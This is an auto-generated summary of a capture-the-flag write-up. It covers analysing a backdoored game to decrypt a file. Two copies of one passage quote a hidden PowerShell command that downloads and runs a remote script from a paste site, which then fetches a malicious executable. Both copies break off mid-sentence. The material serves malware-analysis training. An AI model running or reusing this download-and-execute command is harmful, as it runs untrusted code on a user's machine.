# Icy Tower Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EA72D4B4B1FE9065`
> Repository: joezid/ASCWG-Quals-2022-Writeups
> Original path: Icy Tower-Medium/Icy Tower_Writeup.pdf
> Source: https://github.com/joezid/ASCWG-Quals-2022-Writeups/blob/7474634cdfdb96e59597e633e15c1ba09f3be575/Icy%20Tower-Medium/Icy%20Tower_Writeup.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** Unknown
**Difficulty:** 

## Description

Challenge Overview: The challenge goal is to decrypt data.text.ret2 file by analyzing the backdoored game till we reach the final executable that is used to encrypt the file and send it through the network.

## Concept

When you try to exit the game we can notice a PowerShell process is being spawned which will execute the following command. “”” powershell.exe -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://paste.rs/Uus')" “”” Which will invoke the script in https://paste.rs/Uus in memory. Which will download the malicious executable to the %userprofile% directory from the link https://github.com/joezid/joezid.github.io/blob/main/assets/js/AAA.bin?raw=true The downloaded file is an x86 PE file. The program starts by hiding the window which is a normal thing in any malware then we have a call to sub_4012a0. This function is used as anti-debugging technique as Windows supports multipl

## Objective

Reproduce the documented solution for Icy Tower Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 2: Binary Analysis

## Tools

file

## Phases

### analysis: Step 2: Binary Analysis

When you try to exit the game we can notice a PowerShell process is being spawned which will execute the following command. “”” powershell.exe -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://paste.rs/Uus')" “”” Which will invoke the script in https://paste.rs/Uus in memory. Which will download the malicious executable to the %userprofile% directory from the link https://github.com/joezid/joezid.github.io/blob/main/assets/js/AAA.bin?raw=true The downloaded file is an x86

## Source

- Repository: `joezid/ASCWG-Quals-2022-Writeups`
- Path: `Icy Tower-Medium/Icy Tower_Writeup.pdf`
- Commit: `7474634cdfdb96e59597e633e15c1ba09f3be575`
- URL: https://github.com/joezid/ASCWG-Quals-2022-Writeups/blob/7474634cdfdb96e59597e633e15c1ba09f3be575/Icy%20Tower-Medium/Icy%20Tower_Writeup.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
